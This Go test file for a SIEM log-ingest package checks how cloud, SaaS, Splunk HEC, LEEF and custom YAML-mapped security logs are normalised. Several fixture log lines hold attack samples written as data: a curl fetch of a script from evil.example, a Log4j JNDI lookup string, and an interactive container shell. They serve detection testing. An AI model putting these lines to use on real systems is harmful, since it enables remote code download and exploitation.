package ingest_test

import (
	"encoding/base64"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/phr3nzy/siembox/internal/ingest"
)

func TestUniversalMultiCloudAndSaaSLogNormalization(t *testing.T) {
	fix := setupIngestAuth(t, nil)
	sink := &memSink{}
	h := ingest.NewOTLPHTTPHandler(sink, fix.tenants, fix.meta)

	lines := strings.Join([]string{
		// 1. Azure Activity Log
		`{"time":"2026-06-01T10:00:00Z","resourceId":"/subscriptions/sub-111/resourceGroups/rg-prod/providers/Microsoft.Compute/virtualMachines/vm-1","operationName":"Microsoft.Authorization/roleAssignments/write","category":"Administrative","callerIpAddress":"198.51.100.10","identity":{"claims":{"upn":"admin@example.com"}},"level":"Error","location":"eastus"}`,
		// 2. Azure Entra ID SignInLogs
		`{"time":"2026-06-01T10:00:01Z","tenantId":"entra-ten-1","category":"SignInLogs","operationName":"Sign-in activity","resultType":"50126","properties":{"ipAddress":"198.51.100.11","userPrincipalName":"alice@example.com","status":{"errorCode":50126,"failureReason":"Invalid password"}}}`,
		// 3. Azure Front Door WAF Block
		`{"time":"2026-06-01T10:00:02Z","resourceId":"/subscriptions/sub-111/resourceGroups/rg-edge/providers/Microsoft.Network/frontdoors/fd-1","category":"FrontDoorWebApplicationFirewallLog","properties":{"action":"Block","clientIp":"198.51.100.12","requestUri":"/admin/config","policyId":"fd-waf-policy"}}`,
		// 4. Azure NSG Flow
		`{"time":"2026-06-01T10:00:03Z","resourceId":"/subscriptions/sub-111/resourceGroups/rg-net/providers/Microsoft.Network/networkSecurityGroups/nsg-1","category":"NetworkSecurityGroupFlowEvent","operationName":"NetworkSecurityGroupFlows"}`,
		// 5. GCP Cloud Audit
		`{"logName":"projects/prod-sec-proj/logs/cloudaudit.googleapis.com%2Factivity","receiveTimestamp":"2026-06-01T10:00:04Z","severity":"NOTICE","resource":{"labels":{"project_id":"prod-sec-proj","location":"us-central1"}},"protoPayload":{"@type":"type.googleapis.com/google.cloud.audit.AuditLog","serviceName":"iam.googleapis.com","methodName":"google.iam.admin.v1.CreateServiceAccountKey","resourceName":"projects/prod-sec-proj/serviceAccounts/ci@prod.iam.gserviceaccount.com","authenticationInfo":{"principalEmail":"devops@example.com"},"requestMetadata":{"callerIp":"203.0.113.20","callerSuppliedUserAgent":"gcloud/480.0"},"status":{"code":7,"message":"Permission denied"}}}`,
		// 6. GCP Cloud Armor WAF
		`{"logName":"projects/prod-sec-proj/logs/requests","receiveTimestamp":"2026-06-01T10:00:05Z","severity":"WARNING","httpRequest":{"requestMethod":"GET","requestUrl":"/wp-login.php","status":403,"remoteIp":"203.0.113.21","userAgent":"Mozilla/5.0"},"jsonPayload":{"enforcedSecurityPolicy":{"name":"edge-armor-policy","outcome":"DENY"}}}`,
		// 7. GCP VPC Flow
		`{"logName":"projects/prod-sec-proj/logs/compute.googleapis.com%2Fvpc_flows","receiveTimestamp":"2026-06-01T10:00:06Z","resource":{"labels":{"project_id":"prod-sec-proj","location":"us-east1"}},"jsonPayload":{"bytes_sent":"4096","connection":{"src_ip":"10.1.0.5","dest_ip":"198.51.100.30","src_port":51234,"dest_port":443}}}`,
		// 8. AWS GuardDuty
		`{"schemaVersion":"2.0","accountId":"123456789012","region":"us-east-1","source":"aws.guardduty","type":"UnauthorizedAccess:IAMUser/MaliciousIPCaller.Custom","severity":8.0,"title":"API invoked from threat list IP","resource":{"resourceType":"AccessKey","accessKeyDetails":{"principalId":"AIDA123","userName":"deploy-bot"}},"service":{"serviceName":"guardduty","action":{"awsApiCallAction":{"remoteIpDetails":{"ipAddressV4":"198.51.100.40"}}}}}`,
		// 9. AWS VPC Flow JSON
		`{"account-id":"123456789012","region":"us-east-1","interface-id":"eni-abc123","srcaddr":"198.51.100.50","dstaddr":"10.0.1.15","srcport":44444,"dstport":22,"protocol":"6","bytes":1200,"action":"REJECT"}`,
		// 10. OCSF JSON Log (Authentication class_uid=3002)
		`{"class_uid":3002,"class_name":"Authentication","activity_name":"Logon","severity_id":4,"time":1764350020000,"message":"Kerberos pre-auth failure","metadata":{"product":{"name":"CrowdStrike Falcon","vendor_name":"CrowdStrike"}},"cloud":{"provider":"aws","account":{"uid":"123456789012"},"region":"eu-central-1"},"src_endpoint":{"ip":"203.0.113.60","port":53112},"actor":{"user":{"name":"svc-backup"}}}`,
		// 11. Kubernetes Audit Event
		`{"kind":"Event","apiVersion":"audit.k8s.io/v1","verb":"create","stage":"ResponseComplete","requestReceivedTimestamp":"2026-06-01T10:00:10Z","user":{"username":"system:serviceaccount:kube-system:ci"},"sourceIPs":["::ffff:203.0.113.70"],"userAgent":"kubectl/v1.30.0","requestURI":"/api/v1/namespaces/prod/secrets","objectRef":{"namespace":"prod","resource":"secrets","name":"db-creds"},"responseStatus":{"code":403}}`,
		// 12. Okta System Log
		`{"uuid":"okta-evt-1","published":"2026-06-01T10:00:11Z","eventType":"user.session.start","displayMessage":"User login failed","outcome":{"result":"FAILURE"},"actor":{"alternateId":"bob@example.com"},"client":{"ipAddress":"198.51.100.80","userAgent":{"rawUserAgent":"Chrome/125"}}}`,
		// 13. GitHub Audit Log
		`{"@timestamp":1764350030000,"org":"acme-org","repo":"acme-org/core","actor":"octocat","actor_ip":"203.0.113.90","action":"org.disable_two_factor_requirement"}`,
		// 14. Microsoft 365 Audit
		`{"CreationTime":"2026-06-01T10:00:12Z","OrganizationId":"m365-org-1","Workload":"Exchange","Operation":"Set-Mailbox","UserId":"admin@example.com","ClientIP":"198.51.100.91","ResultStatus":"Failed"}`,
		// 15. Google Workspace Audit
		`{"id":{"customerId":"C012345","applicationName":"admin","time":"2026-06-01T10:00:13Z"},"actor":{"email":"super@example.com"},"ipAddress":"198.51.100.92"}`,
		// 16. Tetragon process_exec
		`{"node_name":"worker-node-7","time":"2026-06-01T10:00:14Z","process_exec":{"process":{"binary":"/usr/bin/curl","arguments":"-s http://evil.example/p.sh","pod":{"name":"web-0","namespace":"prod"}}}}`,
		// 17. Suricata EVE Alert
		`{"timestamp":"2026-06-01T10:00:15Z","event_type":"alert","src_ip":"198.51.100.99","src_port":54321,"dest_ip":"10.0.2.8","dest_port":80,"proto":"TCP","alert":{"signature":"ET EXPLOIT Potential Log4j JNDI"},"http":{"hostname":"app.example","url":"/login","http_method":"POST","status":200,"http_user_agent":"${jndi:ldap://x}"}}`,
		// 18. Generic Falco JSON
		`{"rule":"Terminal shell in container","priority":"WARNING","output":"Notice A shell was spawned in container","output_fields":{"container.id":"ctr-99","k8s.ns.name":"prod","k8s.pod.name":"api-0","proc.cmdline":"/bin/sh -i","user.name":"root","fd.cip":"10.2.3.4"}}`,
	}, "\n")

	req := httptest.NewRequest(http.MethodPost, "/api/v1/ingest/ndjson", strings.NewReader(lines))
	req.Header.Set("Authorization", "Bearer "+fix.ingestKey)
	rec := httptest.NewRecorder()
	h.HandleNDJSONHTTP(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("HandleNDJSONHTTP status=%d body=%s", rec.Code, rec.Body.String())
	}

	logs, _, _ := sink.snapshot()
	if len(logs) != 18 {
		t.Fatalf("expected 18 logs, got %d", len(logs))
	}

	// Spot check each platform's canonical normalization
	checks := []struct {
		idx     int
		service string
		sev     string
		attrs   map[string]string
	}{
		{0, "azure-activity", "ERROR", map[string]string{"cloud.provider": "azure", "cloud.account.id": "sub-111", "src_ip": "198.51.100.10", "user.name": "admin@example.com"}},
		{1, "azure-entra-id", "WARN", map[string]string{"cloud.provider": "azure", "cloud.account.id": "entra-ten-1", "src_ip": "198.51.100.11", "user.name": "alice@example.com"}},
		{2, "azure-waf", "WARN", map[string]string{"azure.waf.action": "BLOCK", "waf.action": "BLOCK", "src_ip": "198.51.100.12", "http.target": "/admin/config"}},
		{3, "azure-nsg-flow", "INFO", map[string]string{"cloud.provider": "azure", "cloud.event_name": "NetworkSecurityGroupFlows"}},
		{4, "gcp-audit", "WARN", map[string]string{"cloud.provider": "gcp", "cloud.account.id": "prod-sec-proj", "src_ip": "203.0.113.20", "user.name": "devops@example.com", "cloud.error_code": "7"}},
		{5, "gcp-cloud-armor", "WARN", map[string]string{"cloud.provider": "gcp", "gcp.armor.action": "DENY", "waf.action": "BLOCK", "src_ip": "203.0.113.21", "http.status_code": "403"}},
		{6, "gcp-vpc-flow", "INFO", map[string]string{"cloud.provider": "gcp", "src_ip": "10.1.0.5", "dst_ip": "198.51.100.30", "network.dst_port": "443"}},
		{7, "aws-guardduty", "ERROR", map[string]string{"cloud.provider": "aws", "cloud.account.id": "123456789012", "src_ip": "198.51.100.40", "user.name": "deploy-bot"}},
		{8, "aws-vpc-flow", "WARN", map[string]string{"cloud.provider": "aws", "network.action": "REJECT", "network.dst_port": "22", "src_ip": "198.51.100.50"}},
		{9, "crowdstrike-falcon", "ERROR", map[string]string{"cloud.provider": "aws", "cloud.event_name": "Logon", "src_ip": "203.0.113.60", "user.name": "svc-backup"}},
		{10, "k8s-audit", "WARN", map[string]string{"k8s.verb": "create", "k8s.namespace": "prod", "k8s.resource": "secrets", "src_ip": "203.0.113.70", "http.status_code": "403"}},
		{11, "okta", "WARN", map[string]string{"cloud.provider": "okta", "event.outcome": "FAILURE", "user.name": "bob@example.com", "src_ip": "198.51.100.80"}},
		{12, "github-audit", "INFO", map[string]string{"cloud.provider": "github", "cloud.account.id": "acme-org", "user.name": "octocat", "src_ip": "203.0.113.90"}},
		{13, "m365-exchange", "WARN", map[string]string{"cloud.provider": "microsoft-365", "cloud.event_name": "Set-Mailbox", "user.name": "admin@example.com", "src_ip": "198.51.100.91"}},
		{14, "google-workspace-admin", "INFO", map[string]string{"cloud.provider": "google-workspace", "cloud.account.id": "C012345", "user.name": "super@example.com", "src_ip": "198.51.100.92"}},
		{15, "tetragon", "INFO", map[string]string{"process.executable": "/usr/bin/curl", "k8s.pod_name": "web-0", "k8s.namespace": "prod"}},
		{16, "suricata", "WARN", map[string]string{"src_ip": "198.51.100.99", "dst_ip": "10.0.2.8", "network.dst_port": "80", "http.host": "app.example"}},
		{17, "falco", "WARN", map[string]string{"falco.rule": "Terminal shell in container", "container.id": "ctr-99", "k8s.pod_name": "api-0", "user.name": "root"}},
	}

	for _, tc := range checks {
		got := logs[tc.idx]
		if got.Service != tc.service {
			t.Fatalf("idx %d: service=%q, want %q (attrs=%+v)", tc.idx, got.Service, tc.service, got.Attrs)
		}
		if got.Severity != tc.sev {
			t.Fatalf("idx %d (%s): severity=%q, want %q", tc.idx, tc.service, got.Severity, tc.sev)
		}
		for k, want := range tc.attrs {
			if got.Attrs[k] != want {
				t.Fatalf("idx %d (%s): Attrs[%q]=%q, want %q", tc.idx, tc.service, k, got.Attrs[k], want)
			}
		}
	}
}

func TestCloudBatchEnvelopeExpansionAndBounds(t *testing.T) {
	// 1. AWS CloudTrail Records[]
	ctEnv := `{"Records":[{"eventSource":"iam.amazonaws.com","eventName":"CreateUser","awsRegion":"us-east-1","sourceIPAddress":"198.51.100.1"},{"eventSource":"sts.amazonaws.com","eventName":"AssumeRole","awsRegion":"us-west-2","sourceIPAddress":"198.51.100.2"}]}`
	recs, err := ingest.ExpandJSONPayload([]byte(ctEnv))
	if err != nil || len(recs) != 2 {
		t.Fatalf("CloudTrail envelope: len=%d err=%v", len(recs), err)
	}

	// 2. Azure Event Hub records[]
	azEnv := `{"records":[{"category":"Administrative","operationName":"Microsoft.Storage/storageAccounts/write","resourceId":"/subscriptions/s1/resourceGroups/rg/providers/Microsoft.Storage/storageAccounts/sa1"}]}`
	recs, err = ingest.ExpandJSONPayload([]byte(azEnv))
	if err != nil || len(recs) != 1 {
		t.Fatalf("Azure envelope: len=%d err=%v", len(recs), err)
	}

	// 3. AWS Kinesis Firehose base64 records[].data wrapping CloudWatch DATA_MESSAGE
	cwInner := `{"messageType":"DATA_MESSAGE","logGroup":"/aws/lambda/auth-fn","logEvents":[{"id":"1","timestamp":1764350000000,"message":"{\"level\":\"ERROR\",\"msg\":\"token rejected\"}"}]}`
	fhEnv := `{"requestId":"fh-1","records":[{"recordId":"r1","data":"` + base64.StdEncoding.EncodeToString([]byte(cwInner)) + `"}]}`
	recs, err = ingest.ExpandJSONPayload([]byte(fhEnv))
	if err != nil || len(recs) != 1 {
		t.Fatalf("Firehose+CloudWatch envelope: len=%d err=%v", len(recs), err)
	}
	parsed, err := ingest.ParseNDJSONLine("acme", recs[0], time.Now().UTC())
	if err != nil {
		t.Fatalf("ParseNDJSONLine expanded CloudWatch event: %v", err)
	}
	if parsed.Service != "auth-fn" || parsed.Severity != "ERROR" || parsed.Body != "token rejected" {
		t.Fatalf("unexpected Firehose+CloudWatch parsed log: %+v", parsed)
	}

	// 4. GCP Pub/Sub Push base64 envelope
	gcpInner := `{"logName":"projects/p1/logs/cloudaudit.googleapis.com%2Factivity","protoPayload":{"methodName":"SetIamPolicy","serviceName":"resourcemanager.googleapis.com","authenticationInfo":{"principalEmail":"ops@example.com"}}}`
	psEnv := `{"subscription":"projects/p1/subscriptions/siembox","message":{"messageId":"m1","publishTime":"2026-06-01T10:00:00Z","data":"` + base64.StdEncoding.EncodeToString([]byte(gcpInner)) + `"}}`
	recs, err = ingest.ExpandJSONPayload([]byte(psEnv))
	if err != nil || len(recs) != 1 {
		t.Fatalf("GCP Pub/Sub envelope: len=%d err=%v", len(recs), err)
	}

	// 5. Reject nesting depth > maxEnvelopeDepth (depth 3 = Record inside Record inside Record inside Record)
	deep := `{"Records":[{"Records":[{"Records":[{"msg":"too deep"}]}]}]}`
	if _, err := ingest.ExpandJSONPayload([]byte(deep)); err == nil {
		t.Fatalf("expected error for nesting depth exceeding maxEnvelopeDepth")
	}

	// 6. Reject excessive event count (> maxBatchEvents)
	var sb strings.Builder
	sb.WriteByte('[')
	for i := 0; i < 50_005; i++ {
		if i > 0 {
			sb.WriteByte(',')
		}
		sb.WriteString(`{"a":1}`)
	}
	sb.WriteByte(']')
	if _, err := ingest.ExpandJSONPayload([]byte(sb.String())); err == nil {
		t.Fatalf("expected error for batch event count exceeding limit")
	}
}

func TestSplunkHECAndLEEFAndYAMLMappers(t *testing.T) {
	fix := setupIngestAuth(t, nil)
	sink := &memSink{}
	hec := ingest.NewHECHandler(sink, fix.tenants, fix.meta)

	// 1. Health check (no auth required per Splunk HEC probe contract)
	reqH := httptest.NewRequest(http.MethodGet, "/services/collector/health", nil)
	recH := httptest.NewRecorder()
	hec.HandleHECHealth(recH, reqH)
	if recH.Code != http.StatusOK || !strings.Contains(recH.Body.String(), "healthy") {
		t.Fatalf("HEC health mismatch: code=%d body=%s", recH.Code, recH.Body.String())
	}

	// 2. Invalid token -> 401; non-ingest scope -> 403
	reqBad := httptest.NewRequest(http.MethodPost, "/services/collector/event", strings.NewReader(`{"event":"hi"}`))
	reqBad.Header.Set("Authorization", "Splunk invalid-key")
	recBad := httptest.NewRecorder()
	hec.HandleHECEvent(recBad, reqBad)
	if recBad.Code != http.StatusUnauthorized {
		t.Fatalf("expected 401 for invalid Splunk token, got %d", recBad.Code)
	}

	reqScope := httptest.NewRequest(http.MethodPost, "/services/collector/event", strings.NewReader(`{"event":"hi"}`))
	reqScope.Header.Set("Authorization", "Splunk "+fix.queryKey)
	recScope := httptest.NewRecorder()
	hec.HandleHECEvent(recScope, reqScope)
	if recScope.Code != http.StatusForbidden {
		t.Fatalf("expected 403 for query-scoped Splunk token, got %d", recScope.Code)
	}

	// 3. Concatenated / NDJSON HEC events (string + structured object event)
	hecBody := `{"time":1764350100.25,"host":"hec-host-1","source":"/var/log/auth","sourcetype":"linux_secure","index":"sec","fields":{"env":"prod"},"event":{"msg":"ssh key accepted","severity":"INFO","user":"deploy"}}` + "\n" +
		`{"time":1764350101,"host":"hec-host-2","sourcetype":"syslog","event":"Accepted publickey for root from 203.0.113.5"}`
	reqEv := httptest.NewRequest(http.MethodPost, "/services/collector/event", strings.NewReader(hecBody))
	reqEv.Header.Set("Authorization", "Splunk "+fix.ingestKey)
	recEv := httptest.NewRecorder()
	hec.HandleHECEvent(recEv, reqEv)
	if recEv.Code != http.StatusOK {
		t.Fatalf("HEC event status=%d body=%s", recEv.Code, recEv.Body.String())
	}
	var hecResp struct {
		Code     int `json:"code"`
		Ingested int `json:"ingested"`
	}
	if err := json.Unmarshal(recEv.Body.Bytes(), &hecResp); err != nil || hecResp.Code != 0 || hecResp.Ingested != 2 {
		t.Fatalf("unexpected HEC response: %s (%v)", recEv.Body.String(), err)
	}

	// 4. HEC /raw with query parameters + syslog/LEEF payload
	rawPayload := "<14>Jun  1 10:15:00 qradar-gw LEEF:2.0|IBM|QRadar Guardium|11.5|SQLInjection|^|src=198.51.100.77^dst=10.0.0.12^usrName=dbadmin^sev=8^cat=Attack"
	reqRaw := httptest.NewRequest(http.MethodPost, "/services/collector/raw?source=qradar&sourcetype=ibm:leef&host=edge-fw", strings.NewReader(rawPayload))
	reqRaw.Header.Set("Authorization", "Splunk "+fix.ingestKey)
	recRaw := httptest.NewRecorder()
	hec.HandleHECRaw(recRaw, reqRaw)
	if recRaw.Code != http.StatusOK {
		t.Fatalf("HEC raw status=%d body=%s", recRaw.Code, recRaw.Body.String())
	}

	logs, _, _ := sink.snapshot()
	if len(logs) != 3 {
		t.Fatalf("expected 3 HEC logs, got %d", len(logs))
	}
	if logs[0].Host != "hec-host-1" || logs[0].Attrs["hec.sourcetype"] != "linux_secure" || logs[0].Attrs["env"] != "prod" {
		t.Fatalf("HEC event[0] mismatch: %+v", logs[0])
	}
	if logs[2].Attrs["leef.version"] != "2.0" || logs[2].Attrs["src_ip"] != "198.51.100.77" || logs[2].Attrs["leef.event_id"] != "SQLInjection" || logs[2].Attrs["hec.sourcetype"] != "ibm:leef" {
		t.Fatalf("HEC raw LEEF 2.0 mismatch: %+v", logs[2])
	}

	// 5. Direct ParseSyslog for bare LEEF 1.0, RFC5424 LEEF 2.0 (0x7C / pipe delimiter or 0x09 tab), and RFC3164 LEEF 1.0
	now := time.Date(2026, 6, 1, 12, 0, 0, 0, time.UTC)
	bare1 := ingest.ParseSyslog("acme", "LEEF:1.0|TrendMicro|Deep Security|20.0|400001|src=192.0.2.5\tdst=10.0.0.9\tsev=7\tmsg=Exploit blocked", now)
	if bare1.Attrs["leef.vendor"] != "TrendMicro" || bare1.Attrs["src_ip"] != "192.0.2.5" || bare1.Attrs["dst_ip"] != "10.0.0.9" || bare1.Service != "deep-security" {
		t.Fatalf("bare LEEF 1.0 mismatch: %+v", bare1)
	}
	rfc5424 := ingest.ParseSyslog("acme", "<134>1 2026-06-01T12:00:00Z fw-01 qradar - - - LEEF:2.0|Check Point|VPN-1|R81|Drop|0x7C|src=192.0.2.10|dstPort=443|sev=5", now)
	if rfc5424.Attrs["leef.version"] != "2.0" || rfc5424.Attrs["src_ip"] != "192.0.2.10" || rfc5424.Attrs["network.dst_port"] != "443" {
		t.Fatalf("RFC5424 LEEF 2.0 mismatch: %+v", rfc5424)
	}

	// 6. Declarative YAML log mapper
	dir := t.TempDir()
	yamlSpec := `
name: custom_vpn
match:
  has_keys:
    - vpn_event
    - client_wan
  equals:
    vendor: WireGuardCorp
service: custom-vpn
host_from: gateway
severity_from: risk
severity_map:
  high: WARN
  critical: ERROR
body_from: detail
map_fields:
  src_ip: client_wan
  user.name: peer_user
static_attrs:
  cloud.provider: on-prem
`
	if err := os.WriteFile(filepath.Join(dir, "vpn.yaml"), []byte(yamlSpec), 0o600); err != nil {
		t.Fatal(err)
	}
	mappers, err := ingest.LoadLogMappersFromDir(dir)
	if err != nil || len(mappers) != 1 {
		t.Fatalf("LoadLogMappersFromDir: len=%d err=%v", len(mappers), err)
	}
	ingest.SetCustomLogMappers(mappers)
	t.Cleanup(func() { ingest.SetCustomLogMappers(nil) })

	vpnLine := `{"vendor":"WireGuardCorp","vpn_event":"peer_rejected","client_wan":"203.0.113.123","peer_user":"carol","gateway":"vpn-gw-01","risk":"high","detail":"Invalid WireGuard handshake key"}`
	vpnRec, err := ingest.ParseNDJSONLine("acme", []byte(vpnLine), now)
	if err != nil {
		t.Fatalf("ParseNDJSONLine custom YAML mapper: %v", err)
	}
	if vpnRec.Service != "custom-vpn" || vpnRec.Host != "vpn-gw-01" || vpnRec.Severity != "WARN" ||
		vpnRec.Body != "Invalid WireGuard handshake key" || vpnRec.Attrs["src_ip"] != "203.0.113.123" ||
		vpnRec.Attrs["user.name"] != "carol" || vpnRec.Attrs["cloud.provider"] != "on-prem" {
		t.Fatalf("custom YAML mapper mismatch: %+v", vpnRec)
	}
}
